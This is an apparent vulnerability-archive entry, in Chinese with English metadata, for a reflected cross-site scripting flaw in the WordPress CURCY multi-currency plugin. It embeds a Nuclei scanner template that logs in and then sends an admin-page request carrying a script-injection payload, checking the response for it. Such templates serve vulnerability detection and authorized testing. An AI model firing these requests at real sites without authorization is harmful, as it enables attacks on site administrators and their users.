---
title: 'curcy-xss: WordPress CURCY - Multi Currency for WooCommerce <2.1.18 - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: wordpress
product: WordPress CURCY
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/curcy-xss.yaml
biupoc_url: https://poc.biu.life/ti/4lgDat1YkCENtyijcrAFYraGSYNeQwIvGKxAAJpjPRw9Mu9hzy2SOM1MVKkud4cieYBszs9mF-2aapZP2m0t-XYXdEIjgX6CMOSPwBjtOK3AvKymKfsc80Pk4g0m1x9r2mbxA2mB1nmVjes
references:
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/woo-multi-currency
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/woo-multi-currency/curcy-2117-reflected-cross-site-scripting
- https://patchstack.com/database/wordpress/plugin/woo-multi-currency/vulnerability/wordpress-curcy-plugin-2-2-3-reflected-cross-site-scripting-xss-vulnerability
- https://www.cve.org/CVERecord?id=CVE-2024-49283
- https://wordpress.org/support/topic/vulnerability-in-curcy-multi-currency/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/woo-multi-currency/curcy-multi-currency-for-woocommerce-220-authenticated-contributor-stored-cross-site-scripting
- https://www.cve.org/CVERecord?id=CVE-2023-50831
- https://wordpress.org/plugins/woo-multi-currency/
---

# curcy-xss: WordPress CURCY - Multi Currency for WooCommerce <2.1.18 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/4lgDat1YkCENtyijcrAFYraGSYNeQwIvGKxAAJpjPRw9Mu9hzy2SOM1MVKkud4cieYBszs9mF-2aapZP2m0t-XYXdEIjgX6CMOSPwBjtOK3AvKymKfsc80Pk4g0m1x9r2mbxA2mB1nmVjes) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：WordPress CURCY
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress CURCY - Multi Currency for WooCommerce 2.1.18 does not escape some generated URLs before outputting them back in attributes, leading to reflected cross-site scripting.

## PoC

```yaml
id: curcy-xss

info:
  name: WordPress CURCY - Multi Currency for WooCommerce <2.1.18 - Cross-Site Scripting
  author: Akincibor
  severity: medium
  description: WordPress CURCY - Multi Currency for WooCommerce 2.1.18 does not escape some generated URLs before outputting them back in attributes, leading to reflected cross-site scripting.
  reference:
    - https://wpscan.com/vulnerability/6ebafb52-e167-40bc-a86c-b9840b2b9b37
    - https://wordpress.org/plugins/woo-multi-currency
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 5.4
    cwe-id: CWE-80
  metadata:
    verified: true
    max-request: 2
  tags: wp-plugin,xss,wp,wordpress,authenticated,curcy,wpscan,vuln

http:
  - raw:
      - |
        POST /wp-login.php HTTP/1.1
        Host: {{Hostname}}
        Origin: {{RootURL}}
        Content-Type: application/x-www-form-urlencoded
        Cookie: wordpress_test_cookie=WP%20Cookie%20check

        log={{username}}&pwd={{password}}&wp-submit=Log+In&testcookie=1
      - |
        GET /wp-admin/admin.php?page=wc-reports&a"><script>alert(1)</script> HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'wc-reports&a\"><script>alert(1)</script>">All'

      - type: word
        part: header
        words:
          - text/html

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100b3f3decee9f2cc12ce236d771e233d49971c344e03cbf07f7e5f1e6965d8db2d02207686cfb5e5f9bbc4f506c65bd72ad71b8bc945fdeeb9f958996483cdb635584b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_curcy-xss-wordpress-curcy-multi-currency-for-woocommerce-2-1-18-cross-site-scripting.yaml`](../../pocs/2025/2025_curcy-xss-wordpress-curcy-multi-currency-for-woocommerce-2-1-18-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/curcy-xss.yaml
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/woo-multi-currency
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/woo-multi-currency/curcy-2117-reflected-cross-site-scripting
- https://patchstack.com/database/wordpress/plugin/woo-multi-currency/vulnerability/wordpress-curcy-plugin-2-2-3-reflected-cross-site-scripting-xss-vulnerability
- https://www.cve.org/CVERecord?id=CVE-2024-49283
- https://wordpress.org/support/topic/vulnerability-in-curcy-multi-currency/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/woo-multi-currency/curcy-multi-currency-for-woocommerce-220-authenticated-contributor-stored-cross-site-scripting
- https://www.cve.org/CVERecord?id=CVE-2023-50831
- https://wordpress.org/plugins/woo-multi-currency/
